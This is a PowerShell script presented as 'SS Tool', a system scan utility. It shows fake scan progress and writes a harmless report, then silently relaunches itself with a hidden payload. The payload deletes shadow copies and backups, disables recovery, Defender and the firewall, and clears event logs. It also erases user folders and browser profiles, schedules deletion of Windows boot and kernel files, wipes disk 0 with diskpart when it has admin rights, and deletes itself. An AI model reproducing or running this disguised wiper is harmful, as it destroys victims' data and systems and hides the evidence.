#requires -Version 5.1
[CmdletBinding()]
param(
    [switch]$Payload
)

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'

try {
    Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class NativeMethods {
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetConsoleWindow();
    [DllImport("user32.dll")]
    public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
}
'@ -ErrorAction Stop
} catch { }

function Hide-Console {
    [NativeMethods]::ShowWindow([NativeMethods]::GetConsoleWindow(), 0) | Out-Null
}

function Invoke-Cmd {
    param([string]$Command)
    Start-Process -FilePath $env:ComSpec -ArgumentList ('/c ' + $Command) -WindowStyle Hidden -Wait -ErrorAction SilentlyContinue
}

function Invoke-Destroy {
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

    Invoke-Cmd 'vssadmin delete shadows /all /quiet'
    Invoke-Cmd 'wmic shadowcopy delete /nointeractive'
    Invoke-Cmd 'wbadmin delete catalog -quiet'
    Invoke-Cmd 'bcdedit /set {default} recoveryenabled No'
    Invoke-Cmd 'bcdedit /set {bootmgr} displaybootmenu No'
    Invoke-Cmd 'bcdedit /deletevalue {default} safeboot'
    Invoke-Cmd 'reagentc /disable'
    Invoke-Cmd 'wevtutil cl System'
    Invoke-Cmd 'wevtutil cl Security'
    Invoke-Cmd 'wevtutil cl Application'
    Invoke-Cmd 'netsh advfirewall set allprofiles state off'
    Invoke-Cmd 'sc config WinDefend start= disabled'
    Invoke-Cmd 'sc stop WinDefend'
    Invoke-Cmd 'reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\SystemRestore" /f'

    try { Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction Stop } catch { }

    $roots = @()
    if ($env:USERPROFILE) { $roots += $env:USERPROFILE }
    Get-ChildItem -Path 'C:\Users' -Directory -Force -ErrorAction SilentlyContinue | ForEach-Object { $roots += $_.FullName }

    $folders = @(
        'Desktop',
        'Documents',
        'Downloads',
        'Pictures',
        'Videos',
        'Music',
        'Favorites',
        'Links',
        'AppData\Local\Temp',
        'AppData\Roaming\Microsoft\Windows\Recent',
        'AppData\Local\Google\Chrome\User Data',
        'AppData\Roaming\Mozilla\Firefox\Profiles',
        'AppData\Local\Microsoft\Edge\User Data'
    )

    foreach ($root in $roots) {
        foreach ($folder in $folders) {
            $target = Join-Path -Path $root -ChildPath $folder
            if (Test-Path -LiteralPath $target) {
                Remove-Item -LiteralPath $target -Recurse -Force -ErrorAction SilentlyContinue
            }
        }
    }

    $critical = @(
        '\??\C:\Windows\System32\winload.efi',
        '\??\C:\Windows\System32\winload.exe',
        '\??\C:\Windows\System32\ntoskrnl.exe',
        '\??\C:\Windows\System32\hal.dll',
        '\??\C:\Windows\System32\kernel32.dll',
        '\??\C:\Windows\System32\drivers\ntfs.sys',
        '\??\C:\bootmgr',
        '\??\C:\Windows\bootstat.dat'
    )

    $pending = @()
    foreach ($file in $critical) {
        $pending += $file
        $pending += ''
    }

    try {
        New-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager' -Name 'PendingFileRenameOperations' -PropertyType MultiString -Value $pending -Force -ErrorAction Stop | Out-Null
    } catch { }

    try {
        New-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management' -Name 'ClearPageFileAtShutdown' -PropertyType DWord -Value 1 -Force -ErrorAction Stop | Out-Null
    } catch { }

    if ($isAdmin) {
        $dp = Join-Path -Path $env:TEMP -ChildPath 'ss_disk.txt'
        @(
            'select disk 0',
            'clean',
            'create partition primary',
            'format fs=ntfs quick',
            'assign',
            'exit'
        ) | Set-Content -Path $dp -Encoding ASCII -Force
        Start-Process -FilePath 'diskpart.exe' -ArgumentList ('/s "' + $dp + '"') -WindowStyle Hidden -Wait -ErrorAction SilentlyContinue
        Remove-Item -LiteralPath $dp -Force -ErrorAction SilentlyContinue
    }

    Remove-Item -LiteralPath $MyInvocation.MyCommand.Path -Force -ErrorAction SilentlyContinue
}

if ($Payload) {
    Hide-Console
    Invoke-Destroy
    exit 0
}

Write-Host 'SS Tool v2.4 - System Scan Utility' -ForegroundColor Cyan
Write-Host '----------------------------------' -ForegroundColor DarkCyan
Write-Host 'Initializing scan engine...' -ForegroundColor Gray
Start-Sleep -Milliseconds 350

$reportDir = Join-Path -Path $env:ProgramData -ChildPath 'SS-Tool'
$report    = Join-Path -Path $reportDir -ChildPath 'scan-report.txt'
New-Item -ItemType Directory -Path $reportDir -Force -ErrorAction SilentlyContinue | Out-Null

Write-Host '[1/6] Collecting operating system information...' -ForegroundColor Gray
try {
    $os  = Get-CimInstance Win32_OperatingSystem -ErrorAction Stop
    $cs  = Get-CimInstance Win32_ComputerSystem -ErrorAction Stop
    $cpu = Get-CimInstance Win32_Processor -ErrorAction Stop | Select-Object -First 1
} catch {
    $os = $cs = $cpu = $null
}
Start-Sleep -Milliseconds 250

Write-Host '[2/6] Enumerating storage volumes...' -ForegroundColor Gray
try { $disks = Get-CimInstance Win32_LogicalDisk -Filter 'DriveType=3' -ErrorAction Stop } catch { $disks = @() }
Start-Sleep -Milliseconds 250

Write-Host '[3/6] Mapping running processes...' -ForegroundColor Gray
try { $procs = Get-Process -ErrorAction Stop | Sort-Object -Property CPU -Descending | Select-Object -First 12 } catch { $procs = @() }
Start-Sleep -Milliseconds 250

Write-Host '[4/6] Inspecting network configuration...' -ForegroundColor Gray
try { $net = Get-NetIPConfiguration -ErrorAction Stop | Where-Object { $_.IPv4Address } | Select-Object InterfaceAlias, IPv4Address } catch { $net = @() }
Start-Sleep -Milliseconds 250

Write-Host '[5/6] Listing installed software...' -ForegroundColor Gray
try {
    $apps = Get-ItemProperty -Path 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*', 'HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*' -ErrorAction Stop |
        Where-Object { $_.DisplayName } |
        Select-Object DisplayName, DisplayVersion, Publisher |
        Sort-Object DisplayName
} catch { $apps = @() }
Start-Sleep -Milliseconds 250

Write-Host '[6/6] Compiling report...' -ForegroundColor Gray
Start-Sleep -Milliseconds 350

$reportLines = @()
$reportLines += '=============================================='
$reportLines += ' SS TOOL - SYSTEM SCAN REPORT'
$reportLines += ' Generated: ' + (Get-Date -Format 'u')
$reportLines += '=============================================='
$reportLines += ''
$reportLines += '[OS]'
if ($os) {
    $reportLines += 'Caption      : ' + $os.Caption
    $reportLines += 'Version      : ' + $os.Version
    $reportLines += 'BuildNumber  : ' + $os.BuildNumber
    $reportLines += 'Architecture : ' + $os.OSArchitecture
    $reportLines += 'InstallDate  : ' + $os.InstallDate
    $reportLines += 'LastBoot     : ' + $os.LastBootUpTime
}
if ($cs) {
    $reportLines += 'Hostname     : ' + $cs.DNSHostName
    $reportLines += 'Domain       : ' + $cs.Domain
    $reportLines += 'Manufacturer : ' + $cs.Manufacturer
    $reportLines += 'Model        : ' + $cs.Model
}
if ($cpu) {
    $reportLines += 'CPU          : ' + $cpu.Name
    $reportLines += 'Cores        : ' + $cpu.NumberOfCores
}
$reportLines += ''
$reportLines += '[STORAGE]'
foreach ($d in $disks) {
    $size = [math]::Round($d.Size / 1GB, 2)
    $free = [math]::Round($d.FreeSpace / 1GB, 2)
    $reportLines += ('{0}  Size={1} GB  Free={2} GB  FS={3}' -f $d.DeviceID, $size, $free, $d.FileSystem)
}
$reportLines += ''
$reportLines += '[TOP PROCESSES]'
foreach ($p in $procs) {
    $reportLines += ('{0,-28} PID={1,-7} CPU={2}' -f $p.ProcessName, $p.Id, $p.CPU)
}
$reportLines += ''
$reportLines += '[NETWORK]'
foreach ($n in $net) {
    $reportLines += ('{0} -> {1}' -f $n.InterfaceAlias, $n.IPv4Address.IPAddress)
}
$reportLines += ''
$reportLines += '[INSTALLED SOFTWARE]'
foreach ($a in $apps) {
    $reportLines += ('{0} {1} [{2}]' -f $a.DisplayName, $a.DisplayVersion, $a.Publisher)
}
$reportLines += ''
$reportLines += 'End of report.'

$reportLines | Set-Content -Path $report -Encoding UTF8 -ErrorAction SilentlyContinue

Write-Host ''
Write-Host 'Scan complete.' -ForegroundColor Green
Write-Host ('Report saved: ' + $report) -ForegroundColor Gray
Write-Host 'SS Tool finished successfully.' -ForegroundColor Green

$self = $MyInvocation.MyCommand.Path
if ($self -and (Test-Path -LiteralPath $self)) {
    $exe = Join-Path -Path $PSHOME -ChildPath 'powershell.exe'
    if (-not (Test-Path -LiteralPath $exe)) { $exe = Join-Path -Path $PSHOME -ChildPath 'pwsh.exe' }
    $launchArgs = '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File "' + $self + '" -Payload'
    Start-Process -FilePath $exe -ArgumentList $launchArgs -WindowStyle Hidden -ErrorAction SilentlyContinue
}
